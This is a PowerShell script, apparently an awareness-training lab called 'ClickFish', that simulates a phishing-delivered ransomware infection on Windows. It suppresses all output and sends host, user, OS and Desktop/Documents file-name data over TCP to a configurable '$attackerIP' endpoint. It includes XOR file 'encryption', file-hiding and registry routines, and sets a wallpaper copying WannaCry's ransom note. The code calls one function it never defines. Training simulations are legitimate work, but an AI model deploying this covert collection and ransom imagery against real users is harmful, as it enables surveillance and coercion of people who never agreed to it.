# ClickFish Lab - Cliente seguro de demostracion local
# No roba contraseñas reales, no lee contenido de documentos y no crea persistencia.
# Solo envía telemetría controlada para enseñar impacto en el panel.

# ============================================================
# ESTRUCTURA DEL SCRIPT
# 1. Configuracion de IP/puerto del instructor.
# 2. Funciones auxiliares para serializar y enviar eventos.
# 3. Recogida de informacion de sistema/contexto para la demo.
# 4. Simulaciones de impacto para el panel ejecutivo.
# 5. Evento final de cierre de demo.
# ============================================================

$VerbosePreference = "SilentlyContinue"
$InformationPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"
$WarningPreference = "SilentlyContinue"

$attackerIP = "127.0.0.1"
$attackerPort = 4444
$ErrorActionPreference = "SilentlyContinue"

Add-Type @"
using System;
using System.Runtime.InteropServices;

public class WallpaperSetter {
    [DllImport("user32.dll", SetLastError = true)]
    public static extern bool SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);
}
"@

function ConvertTo-Base64Json {
    param([object]$Object)
    $json = $Object | ConvertTo-Json -Depth 8 -Compress
    return [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($json))
}

function Send-LabEvent {
    param(
[string]$Type,
[string]$Severity,
[object]$Data
    )

    $packet = @{
timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
host      = $env:COMPUTERNAME
user      = $env:USERNAME
type      = $Type
severity  = $Severity
data      = ConvertTo-Base64Json -Object $Data
    } | ConvertTo-Json -Depth 8 -Compress

    try {
$client = New-Object System.Net.Sockets.TCPClient($attackerIP, $attackerPort)
$stream = $client.GetStream()
$bytes = [Text.Encoding]::UTF8.GetBytes($packet)
$stream.Write($bytes, 0, $bytes.Length)
$stream.Flush()
$client.Close()
# Write-Host "[OK] Enviado: $Type"
    }
    catch {
# Write-Host "[ERROR] No se pudo enviar $($Type): $($_.Exception.Message)"
    }
}

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class ShellNotify {
    [DllImport("shell32.dll")]
    public static extern void SHChangeNotify(int wEventId, uint uFlags, IntPtr dwItem1, IntPtr dwItem2);
}
"@

function Initialize-ClickFishDemoDir {
    param(
        [string]$SubDir = "ClickFishDemo"
    )
    $demoDir = Join-Path $env:TEMP $SubDir
    if (!(Test-Path $demoDir)) {
        New-Item -ItemType Directory -Path $demoDir -Force | Out-Null
    }
    return $demoDir
}

function Get-PreparedDemoManifestPath {
    param(
        [string]$DemoDir = $(Initialize-ClickFishDemoDir)
    )
    return Join-Path $DemoDir "prepared_demo_files.json"
}

function Load-PreparedDemoFiles {
    param(
        [string]$DemoDir = $(Initialize-ClickFishDemoDir)
    )

    $manifestPath = Get-PreparedDemoManifestPath -DemoDir $DemoDir
    if (!(Test-Path -LiteralPath $manifestPath)) { return @() }

    try {
        $raw = Get-Content -Path $manifestPath -Raw -ErrorAction Stop
        if ([string]::IsNullOrWhiteSpace($raw)) { return @() }
        return @($raw | ConvertFrom-Json -ErrorAction Stop)
    }
    catch {
        Send-LabEvent -Type "prepared_manifest_read_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $manifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        return @()
    }
}

function Save-PreparedDemoFiles {
    param(
        [string]$DemoDir,
        [object]$Entries
    )

    $manifestPath = Get-PreparedDemoManifestPath -DemoDir $DemoDir
    try {
        $Entries | ConvertTo-Json -Depth 8 | Out-File -FilePath $manifestPath -Force -Encoding UTF8
    }
    catch {
        Send-LabEvent -Type "prepared_manifest_write_error" -Severity "medium" -Data @{ error = $_.Exception.Message; path = $manifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        throw
    }
}

function Get-PreparedDemoVariantPath {
    param(
        [string]$DesiredPath
    )

    $directory = [IO.Path]::GetDirectoryName($DesiredPath)
    $base = [IO.Path]::GetFileNameWithoutExtension($DesiredPath)
    $ext = [IO.Path]::GetExtension($DesiredPath)
    $count = 0
    do {
        $suffix = if ($count -eq 0) { "_DEMO" } else { "_DEMO$count" }
        $candidate = Join-Path $directory ("$base$suffix$ext")
        $count++
    } while (Test-Path -LiteralPath $candidate)
    return $candidate
}

function Create-DemoDocxSample {
    param(
        [string]$DestinationPath,
        [string]$Content
    )

    $tempDir = Join-Path $env:TEMP ("clickfish_docx_" + [Guid]::NewGuid().ToString("N"))
    $relsDir = Join-Path $tempDir "_rels"
    $wordDir = Join-Path $tempDir "word"
    New-Item -ItemType Directory -Path $relsDir -Force | Out-Null
    New-Item -ItemType Directory -Path $wordDir -Force | Out-Null

    $relsXml = @"
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>
"@
    $contentTypesXml = @"
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>
"@

    $paragraphs = $Content -split "`n" | ForEach-Object {
        $line = $_ -replace '&', '&amp;' -replace '<', '&lt;' -replace '>', '&gt;'
        "<w:p><w:r><w:t>$line</w:t></w:r></w:p>"
    }
    $documentXml = @"
<?xml version='1.0' encoding='UTF-8' standalone='yes'?>
<w:document xmlns:w='http://schemas.openxmlformats.org/wordprocessingml/2006/main'>
  <w:body>
$($paragraphs -join "`n")
    <w:sectPr><w:pgSz w:w='11906' w:h='16838'/></w:sectPr>
  </w:body>
</w:document>
"@

    Set-Content -Path (Join-Path $relsDir ".rels") -Value $relsXml -Encoding UTF8
    Set-Content -Path (Join-Path $tempDir "[Content_Types].xml") -Value $contentTypesXml -Encoding UTF8
    Set-Content -Path (Join-Path $wordDir "document.xml") -Value $documentXml -Encoding UTF8

    Compress-Archive -Path (Join-Path $tempDir "*") -DestinationPath $DestinationPath -Force
    Remove-Item -LiteralPath $tempDir -Recurse -Force -ErrorAction SilentlyContinue
}

function Create-DemoXlsxSample {
    param(
        [string]$DestinationPath,
        [string]$Content
    )

    $tempDir = Join-Path $env:TEMP ("clickfish_xlsx_" + [Guid]::NewGuid().ToString("N"))
    $relsDir = Join-Path $tempDir "_rels"
    $xlDir = Join-Path $tempDir "xl"
    $xlRelsDir = Join-Path $xlDir "_rels"
    $worksheetsDir = Join-Path $xlDir "worksheets"
    New-Item -ItemType Directory -Path $relsDir -Force | Out-Null
    New-Item -ItemType Directory -Path $xlDir -Force | Out-Null
    New-Item -ItemType Directory -Path $xlRelsDir -Force | Out-Null
    New-Item -ItemType Directory -Path $worksheetsDir -Force | Out-Null

    $relsXml = @"
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>
"@
    $workbookRelsXml = @"
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
</Relationships>
"@
    $contentTypesXml = @"
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
</Types>
"@
    $workbookXml = @"
<?xml version='1.0' encoding='UTF-8' standalone='yes'?>
<workbook xmlns='http://schemas.openxmlformats.org/spreadsheetml/2006/main' xmlns:r='http://schemas.openxmlformats.org/officeDocument/2006/relationships'>
  <sheets>
    <sheet name='Resumen' sheetId='1' r:id='rId1'/>
  </sheets>
</workbook>
"@
    $rows = $Content -split "`n"
    $sheetRows = @()
    for ($rowIndex = 0; $rowIndex -lt $rows.Count; $rowIndex++) {
        $rowNumber = $rowIndex + 1
        $cells = $rows[$rowIndex] -split ";"
        $cellsXml = $cells | ForEach-Object -Begin { $colIndex = 0 } -Process {
            $colName = [char]([int][char]'A' + $colIndex)
            $value = ($_ -replace '&', '&amp;' -replace '<', '&lt;' -replace '>', '&gt;').Trim()
            $colIndex++
            "      <c r='$colName$rowNumber' t='inlineStr'><is><t>$value</t></is></c>"
        }
        $sheetRows += "    <row r='$rowNumber'>`n$($cellsXml -join "`n")`n    </row>"
    }
    $sheetXml = @"
<?xml version='1.0' encoding='UTF-8' standalone='yes'?>
<worksheet xmlns='http://schemas.openxmlformats.org/spreadsheetml/2006/main'>
  <sheetData>
$($sheetRows -join "`n")
  </sheetData>
</worksheet>
"@

    Set-Content -Path (Join-Path $relsDir ".rels") -Value $relsXml -Encoding UTF8
    Set-Content -Path (Join-Path $xlDir "workbook.xml") -Value $workbookXml -Encoding UTF8
    Set-Content -Path (Join-Path $xlRelsDir "workbook.xml.rels") -Value $workbookRelsXml -Encoding UTF8
    Set-Content -Path (Join-Path $worksheetsDir "sheet1.xml") -Value $sheetXml -Encoding UTF8
    Set-Content -Path (Join-Path $tempDir "[Content_Types].xml") -Value $contentTypesXml -Encoding UTF8

    Compress-Archive -Path (Join-Path $tempDir "*") -DestinationPath $DestinationPath -Force
    Remove-Item -LiteralPath $tempDir -Recurse -Force -ErrorAction SilentlyContinue
}

function Create-DemoPdfSample {
    param(
        [string]$DestinationPath,
        [string]$Content
    )

    $Content | Set-Content -Path $DestinationPath -Encoding UTF8 -Force
}

function Create-DemoZipSample {
    param(
        [string]$DestinationPath,
        [string]$DemoDir
    )
    $zipSourceDir = Join-Path $DemoDir "zip_source"
    if (Test-Path -LiteralPath $zipSourceDir) {
        Remove-Item -LiteralPath $zipSourceDir -Recurse -Force -ErrorAction SilentlyContinue
    }
    New-Item -ItemType Directory -Path $zipSourceDir -Force | Out-Null
    $innerFile = Join-Path $zipSourceDir "Resumen_Fotos_Evento.txt"
    @"
Resumen del evento:
- Fecha: 18 de junio de 2026
- Lugar: Centro de Convenciones Iberia
- Cliente: Grupo Solartec
- Fotografías: 42 imágenes de producto y evento
"@ | Set-Content -Path $innerFile -Encoding UTF8 -Force
    Compress-Archive -LiteralPath (Join-Path $zipSourceDir "*") -DestinationPath $DestinationPath -Force
    Remove-Item -LiteralPath $zipSourceDir -Recurse -Force -ErrorAction SilentlyContinue
}

function Ensure-ClickFishDemoSampleFiles {
    param(
        [string]$DemoDir = $(Initialize-ClickFishDemoDir)
    )

    $preparedManifestPath = Get-PreparedDemoManifestPath -DemoDir $DemoDir
    $existingEntries = @()
    if (Test-Path -LiteralPath $preparedManifestPath) {
        $existingEntries = Load-PreparedDemoFiles -DemoDir $DemoDir
        if ($existingEntries.Count -gt 0 -and ($existingEntries | Where-Object { -not (Test-Path -LiteralPath $_.path) }).Count -eq 0) {
            return $existingEntries
        }
    }

    $samples = Get-DemoSampleFileMap
    $entries = @()

    foreach ($path in $samples.Keys) {
        $finalPath = $path
        if (Test-Path -LiteralPath $finalPath) {
            $matched = $existingEntries | Where-Object { $_.path -eq $finalPath -and $_.created_by_clickfish -eq $true }
            if (-not $matched) {
                $finalPath = Get-PreparedDemoVariantPath -DesiredPath $finalPath
            }
        }

        try {
            if (-not (Test-Path -LiteralPath $finalPath)) {
                switch ([IO.Path]::GetExtension($finalPath).ToLower()) {
                    ".docx" { Create-DemoDocxSample -DestinationPath $finalPath -Content $samples[$path] }
                    ".xlsx" { Create-DemoXlsxSample -DestinationPath $finalPath -Content $samples[$path] }
                    ".zip"  { Create-DemoZipSample -DestinationPath $finalPath -DemoDir $DemoDir }
                    ".pdf"  { Create-DemoPdfSample -DestinationPath $finalPath -Content $samples[$path] }
                    default  { $samples[$path] | Set-Content -Path $finalPath -Encoding UTF8 -Force }
                }
            }

            $item = Get-Item -LiteralPath $finalPath -Force -ErrorAction Stop
            $hash = Get-FileHash -Algorithm SHA256 -Path $finalPath
            $entries += [ordered]@{
                path = $finalPath
                name = [IO.Path]::GetFileName($finalPath)
                extension = [IO.Path]::GetExtension($finalPath)
                size = $item.Length
                sha256 = $hash.Hash
                created_by_clickfish = $true
                timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
            }
        }
        catch {
            Send-LabEvent -Type "demo_file_create_error" -Severity "low" -Data @{ desired_path = $path; actual_path = $finalPath; error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    Save-PreparedDemoFiles -DemoDir $DemoDir -Entries $entries
    Send-LabEvent -Type "demo_files_prepared" -Severity "low" -Data @{ prepared = $entries.Count; paths = $entries.path; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    return $entries
}

function Protect-DemoFileContent {
    param(
        [string]$SourcePath,
        [string]$DestinationPath
    )
    $originalBytes = [System.IO.File]::ReadAllBytes($SourcePath)
    $sha256 = Get-FileHash -Algorithm SHA256 -Path $SourcePath
    $key = 0xA5
    $encryptedBytes = [byte[]]::new($originalBytes.Length)
    for ($i = 0; $i -lt $originalBytes.Length; $i++) {
        $encryptedBytes[$i] = $originalBytes[$i] -bxor $key
    }
    [System.IO.File]::WriteAllBytes($DestinationPath, $encryptedBytes)
    return [ordered]@{
        original_size = $originalBytes.Length
        encrypted_size = $encryptedBytes.Length
        sha256_original = $sha256.Hash
    }
}

function Unprotect-DemoFileContent {
    param(
        [string]$EncryptedPath,
        [string]$DestinationPath
    )
    $encryptedBytes = [System.IO.File]::ReadAllBytes($EncryptedPath)
    $key = 0xA5
    $decryptedBytes = [byte[]]::new($encryptedBytes.Length)
    for ($i = 0; $i -lt $encryptedBytes.Length; $i++) {
        $decryptedBytes[$i] = $encryptedBytes[$i] -bxor $key
    }
    [System.IO.File]::WriteAllBytes($DestinationPath, $decryptedBytes)
    return $DestinationPath
}

function Get-EncryptedManifestPath {
    param(
        [string]$DemoDir
    )
    return Join-Path $DemoDir "encrypted_manifest.json"
}

function Append-EncryptedManifestEntry {
    param(
        [string]$DemoDir,
        [object]$Entry
    )

    $manifestPath = Get-EncryptedManifestPath -DemoDir $DemoDir
    $entries = @()

    if (Test-Path $manifestPath) {
        try {
            $raw = Get-Content -Path $manifestPath -Raw -ErrorAction Stop
            if (-not [string]::IsNullOrWhiteSpace($raw)) {
                $loaded = $raw | ConvertFrom-Json -ErrorAction Stop
                if ($null -ne $loaded) { $entries = @($loaded) }
            }
        }
        catch {
            $entries = @()
            Send-LabEvent -Type "manifest_read_error" -Severity "low" -Data @{ error = $_.Exception.Message; path = $manifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        }
    }

    $entryObj = [pscustomobject]$Entry
    $entries = @($entries | Where-Object { $_.original_path -ne $entryObj.original_path })
    $entries += $entryObj

    try {
        $entries | ConvertTo-Json -Depth 8 | Out-File -FilePath $manifestPath -Force -Encoding UTF8
    }
    catch {
        Send-LabEvent -Type "manifest_write_error" -Severity "medium" -Data @{ error = $_.Exception.Message; path = $manifestPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        throw
    }
}


function Hide-DemoOriginalFile {
    param(
        [string]$OriginalPath,
        [string]$EncryptedPath,
        [string]$DemoDir,
        [hashtable]$Entry = $null
    )

    try {
        if (-not (Test-Path -LiteralPath $OriginalPath)) {
            Send-LabEvent -Type "original_hidden_skipped" -Severity "low" -Data @{ original_path = $OriginalPath; encrypted_path = $EncryptedPath; reason = "Original no existe"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
            return $false
        }
        if (-not (Test-Path -LiteralPath $EncryptedPath)) {
            Send-LabEvent -Type "original_hidden_skipped" -Severity "low" -Data @{ original_path = $OriginalPath; encrypted_path = $EncryptedPath; reason = "Copia .encrypted no existe"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
            return $false
        }

        $encryptedItem = Get-Item -LiteralPath $EncryptedPath -Force -ErrorAction Stop
        if ($encryptedItem.Length -le 0) {
            Send-LabEvent -Type "original_hidden_skipped" -Severity "low" -Data @{ original_path = $OriginalPath; encrypted_path = $EncryptedPath; reason = "Copia .encrypted vacia"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
            return $false
        }

        $item = Get-Item -LiteralPath $OriginalPath -Force -ErrorAction Stop
        $originalAttributes = $item.Attributes

        # Para que el efecto sea visible incluso si Explorer muestra elementos ocultos,
        # se aplica Hidden + System SOLO sobre archivos preparados por ClickFish.
        $newAttributes = $originalAttributes -bor [System.IO.FileAttributes]::Hidden -bor [System.IO.FileAttributes]::System
        $item.Attributes = $newAttributes

        Start-Sleep -Milliseconds 120
        $check = Get-Item -LiteralPath $OriginalPath -Force -ErrorAction Stop
        $verifiedHidden = (($check.Attributes -band [System.IO.FileAttributes]::Hidden) -ne 0)

        if ($null -eq $Entry) {
            $Entry = [ordered]@{
                original_path = $OriginalPath
                encrypted_path = $EncryptedPath
                original_attributes = $originalAttributes.ToString()
                applied_attributes = $check.Attributes.ToString()
                original_size = $item.Length
                encrypted_size = $encryptedItem.Length
                sha256_original = ""
                sha256_encrypted = ""
                prepared_manifest_source = ""
                created_by_clickfish = $true
                action = "hidden"
                hidden_verified = $verifiedHidden
                timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
            }
        }
        else {
            $Entry.original_attributes = $originalAttributes.ToString()
            $Entry.applied_attributes = $check.Attributes.ToString()
            $Entry.action = "hidden"
            $Entry.hidden_verified = $verifiedHidden
            if (-not $Entry.sha256_encrypted) { $Entry.sha256_encrypted = "" }
            if (-not $Entry.prepared_manifest_source) { $Entry.prepared_manifest_source = "" }
            if (-not $Entry.created_by_clickfish) { $Entry.created_by_clickfish = $true }
        }

        Append-EncryptedManifestEntry -DemoDir $DemoDir -Entry $Entry

        try { [ShellNotify]::SHChangeNotify(0x08000000, 0, [IntPtr]::Zero, [IntPtr]::Zero) } catch {}
        try { ie4uinit.exe -show | Out-Null } catch {}

        if ($verifiedHidden) {
            Send-LabEvent -Type "original_hidden_ok" -Severity "low" -Data $Entry
            return $true
        }
        else {
            Send-LabEvent -Type "original_hidden_error" -Severity "low" -Data @{ original_path = $OriginalPath; encrypted_path = $EncryptedPath; attributes = $check.Attributes.ToString(); reason = "No se pudo verificar Hidden"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
            return $false
        }
    }
    catch {
        if ($Entry) {
            try {
                $Entry.action = "hidden_failed"
                Append-EncryptedManifestEntry -DemoDir $DemoDir -Entry $Entry
            } catch {}
        }
        Send-LabEvent -Type "original_hidden_error" -Severity "low" -Data @{ error = $_.Exception.Message; original_path = $OriginalPath; encrypted_path = $EncryptedPath; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        return $false
    }
}


function Test-ClickFishEncryptedIconState {
    param(
        [string]$DemoDir,
        [string]$AttackerIP = "127.0.0.1",
        [int]$HttpPort = 8080
    )

    $iconPath = Join-Path $DemoDir "applicationpgpencrypted_92766.ico"
    $iconExists = Test-Path $iconPath
    $iconSize = 0
    if ($iconExists) {
        try { $iconSize = (Get-Item -LiteralPath $iconPath -ErrorAction Stop).Length } catch { $iconSize = 0 }
    }

    $encryptedExtValue = $null
    $progidValue = $null
    $defaultIconValue = $null
    try { $encryptedExtValue = (Get-Item "HKCU:\Software\Classes\.encrypted").GetValue("") } catch {}
    try { $progidValue = (Get-Item "HKCU:\Software\Classes\ClickFishEncryptedFile").GetValue("") } catch {}
    try { $defaultIconValue = (Get-Item "HKCU:\Software\Classes\ClickFishEncryptedFile\DefaultIcon").GetValue("") } catch {}

    $state = [ordered]@{
        icon_path = $iconPath
        icon_exists = $iconExists
        icon_size = $iconSize
        encrypted_ext_value = $encryptedExtValue
        progid_value = $progidValue
        default_icon_value = $defaultIconValue
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }

    Send-LabEvent -Type "icon_state_check" -Severity "low" -Data $state
    return $state
}

function Backup-OriginalWallpaper {
    param(
        [string]$DemoDir
    )
    $backupJson = Join-Path $DemoDir "wallpaper_backup.json"
    $wallpaperInfo = [ordered]@{
        original_path = ""
        backup_path = ""
        style = ""
        tile = ""
        timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    }
    try {
        $desktop = Get-ItemProperty "HKCU:\Control Panel\Desktop"
        $wallpaperInfo.original_path = $desktop.Wallpaper
        $wallpaperInfo.style = $desktop.WallpaperStyle
        $wallpaperInfo.tile = $desktop.TileWallpaper

        if ($wallpaperInfo.original_path -and (Test-Path $wallpaperInfo.original_path)) {
            $backupFile = Join-Path $DemoDir ("original_wallpaper_backup" + [IO.Path]::GetExtension($wallpaperInfo.original_path))
            Copy-Item -Path $wallpaperInfo.original_path -Destination $backupFile -Force -ErrorAction SilentlyContinue
            if (Test-Path $backupFile) {
                $wallpaperInfo.backup_path = $backupFile
            }
        }

        $wallpaperInfo | ConvertTo-Json -Depth 5 | Out-File -FilePath $backupJson -Force
        Send-LabEvent -Type "wallpaper_backup_ok" -Severity "medium" -Data $wallpaperInfo
    }
    catch {
        Send-LabEvent -Type "wallpaper_backup_error" -Severity "medium" -Data @{ error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"; demo_dir = $DemoDir }
    }
    return $backupJson
}

function Set-ClickFishWallpaper {
    param(
        [string]$DemoDir
    )
    $wallpaperPath = Join-Path $DemoDir "clickfish_wannacry_style_wallpaper.bmp"
    try {
        Add-Type -AssemblyName System.Drawing
        Add-Type -AssemblyName System.Windows.Forms

        $bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
        $w = [Math]::Max(1280, [int]$bounds.Width)
        $h = [Math]::Max(720, [int]$bounds.Height)

        $bitmap = New-Object System.Drawing.Bitmap $w, $h
        $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
        $graphics.SmoothingMode = [System.Drawing.Drawing2D.SmoothingMode]::AntiAlias
        $graphics.TextRenderingHint = [System.Drawing.Text.TextRenderingHint]::ClearTypeGridFit

        $black = [System.Drawing.Color]::FromArgb(0,0,0)
        $red = [System.Drawing.Color]::FromArgb(214,24,24)
        $darkRed = [System.Drawing.Color]::FromArgb(60,0,0)
        $blue = [System.Drawing.Color]::FromArgb(88,105,210)
        $gray = [System.Drawing.Color]::FromArgb(120,120,120)
        $white = [System.Drawing.Color]::FromArgb(230,230,230)

        $graphics.Clear($black)

        # Sombra roja muy sutil para dar aspecto serio, estilo WannaCry.
        $glowBrush = New-Object System.Drawing.SolidBrush ([System.Drawing.Color]::FromArgb(38,120,0,0))
        $graphics.FillEllipse($glowBrush, [int]($w*0.05), [int]($h*0.10), [int]($w*0.92), [int]($h*0.78))
        $glowBrush.Dispose()

        $titleFont = New-Object System.Drawing.Font("Consolas", 24, [System.Drawing.FontStyle]::Bold)
        $bodyFont = New-Object System.Drawing.Font("Consolas", 17, [System.Drawing.FontStyle]::Regular)
        $smallFont = New-Object System.Drawing.Font("Consolas", 13, [System.Drawing.FontStyle]::Regular)
        $footerFont = New-Object System.Drawing.Font("Consolas", 11, [System.Drawing.FontStyle]::Regular)

        $redBrush = New-Object System.Drawing.SolidBrush $red
        $blueBrush = New-Object System.Drawing.SolidBrush $blue
        $grayBrush = New-Object System.Drawing.SolidBrush $gray
        $whiteBrush = New-Object System.Drawing.SolidBrush $white
        $darkPen = New-Object System.Drawing.Pen $darkRed, 2

        $left = [int]($w * 0.08)
        $top = [int]($h * 0.16)
        $maxWidth = [int]($w * 0.84)

        $graphics.DrawString("Ooops, your important files are encrypted.", $titleFont, $redBrush, $left, $top)

        $y = $top + 82
        $lineH = 34
        $paragraphs = @(
            'If you see this text, but don''t see the "Wana Decrypt0r" window,',
            "then your antivirus removed the decrypt software or you deleted",
            "it from your computer.",
            "",
            "If you need your files you have to run the decrypt software.",
            "",
            'Please find an application file named "@WanaDecryptor@.exe" in',
            "any folder or restore from the antivirus quarantine.",
            "",
            "Run and follow the instructions!"
        )

        foreach ($line in $paragraphs) {
            if ($line -eq "") { $y += 26; continue }
            $graphics.DrawString($line, $bodyFont, $redBrush, $left, $y)
            $y += $lineH
        }

        # Recuadro discreto inferior para remarcar que es una demo autorizada sin romper la estética.
        $boxY = [int]($h * 0.82)
        $graphics.DrawRectangle($darkPen, $left, $boxY, $maxWidth, 72)
        $graphics.DrawString("CLICKFISH DEMO LAB - entorno controlado", $smallFont, $grayBrush, $left + 18, $boxY + 14)
        $graphics.DrawString("Simulacion educativa: los archivos reales no se cifran fuera del escenario preparado.", $footerFont, $grayBrush, $left + 18, $boxY + 42)

        $titleFont.Dispose(); $bodyFont.Dispose(); $smallFont.Dispose(); $footerFont.Dispose()
        $redBrush.Dispose(); $blueBrush.Dispose(); $grayBrush.Dispose(); $whiteBrush.Dispose(); $darkPen.Dispose()
        $graphics.Dispose()
        $bitmap.Save($wallpaperPath, [System.Drawing.Imaging.ImageFormat]::Bmp)
        $bitmap.Dispose()

        Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name Wallpaper -Value $wallpaperPath
        Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name WallpaperStyle -Value "10"
        Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name TileWallpaper -Value "0"
        [WallpaperSetter]::SystemParametersInfo(20, 0, $wallpaperPath, 3) | Out-Null
        [ShellNotify]::SHChangeNotify(0x8000000, 0x0000, [IntPtr]::Zero, [IntPtr]::Zero)

        Send-LabEvent -Type "wallpaper_set_ok" -Severity "medium" -Data @{ path = $wallpaperPath; style = "wannacry_inspired"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        Send-LabEvent -Type "wallpaper_changed" -Severity "medium" -Data @{ path = $wallpaperPath; style = "wannacry_inspired"; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    }
    catch {
        Send-LabEvent -Type "wallpaper_error" -Severity "medium" -Data @{ error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
    }
    return $wallpaperPath
}

function Restore-OriginalWallpaper {
    param(
        [string]$DemoDir
    )
    $backupJson = Join-Path $DemoDir "wallpaper_backup.json"
    if (!(Test-Path $backupJson)) {
        Send-LabEvent -Type "wallpaper_restore_error" -Severity "medium" -Data @{ error = "No existe backup de wallpaper"; path = $backupJson; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        return $false
    }
    try {
        $info = Get-Content $backupJson -Raw | ConvertFrom-Json
        $restorePath = $null
        if ($info.backup_path -and (Test-Path $info.backup_path)) {
            $restorePath = $info.backup_path
        }
        elseif ($info.original_path -and (Test-Path $info.original_path)) {
            $restorePath = $info.original_path
        }

        if (-not $restorePath) {
            throw "No se encontro ruta de wallpaper original válida"
        }

        Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name Wallpaper -Value $restorePath
        if ($info.style) { Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name WallpaperStyle -Value $info.style }
        if ($info.tile) { Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name TileWallpaper -Value $info.tile }
        [WallpaperSetter]::SystemParametersInfo(20, 0, $restorePath, 3) | Out-Null
        [ShellNotify]::SHChangeNotify(0x8000000, 0x0000, [IntPtr]::Zero, [IntPtr]::Zero)

        Send-LabEvent -Type "wallpaper_restore_ok" -Severity "medium" -Data @{ restored_path = $restorePath; original_path = $info.original_path; backup_path = $info.backup_path; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        return $true
    }
    catch {
        Send-LabEvent -Type "wallpaper_restore_error" -Severity "medium" -Data @{ error = $_.Exception.Message; timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss" }
        return $false
    }
}

# Write-Host "ClickFish Lab - enviando eventos seguros a $attackerIP`:$attackerPort"

$os = Get-CimInstance Win32_OperatingSystem
$cs = Get-CimInstance Win32_ComputerSystem
Send-LabEvent -Type "system_info" -Severity "low" -Data @{
    computer_name = $env:COMPUTERNAME
    manufacturer = $cs.Manufacturer
    model = $cs.Model
    os = $os.Caption
    os_version = $os.Version
    architecture = $os.OSArchitecture
    powershell = $PSVersionTable.PSVersion.ToString()
    boot_time = $os.LastBootUpTime
}

Send-LabEvent -Type "user_context" -Severity "medium" -Data @{
    username = $env:USERNAME
    userdomain = $env:USERDOMAIN
    profile = $env:USERPROFILE
    temp = $env:TEMP
    desktop = [Environment]::GetFolderPath("Desktop")
    documents = [Environment]::GetFolderPath("MyDocuments")
    note = "Contexto local. No se envían secretos."
}

$desktop = [Environment]::GetFolderPath("Desktop")
$docs = [Environment]::GetFolderPath("MyDocuments")
$items = @()
foreach ($folder in @($desktop, $docs)) {
    if (Test-Path $folder) {
Get-ChildItem -Path $folder -File -ErrorAction SilentlyContinue | Select-Object -First 8 | ForEach-Object {
    $items += @{
folder = $folder
name = $_.Name
extension = $_.Extension
size_kb = [math]::Round($_.Length / 1KB, 2)
modified = $_.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss")
    }
}
    }
}
Send-LabEvent -Type "file_metadata" -Severity "medium" -Data @{
    total_items = $items.Count
    sampled_locations = @("Desktop", "Documents")
    files = $items
    safety = "Solo metadatos/nombres de archivo. No se lee ni envía contenido."
}

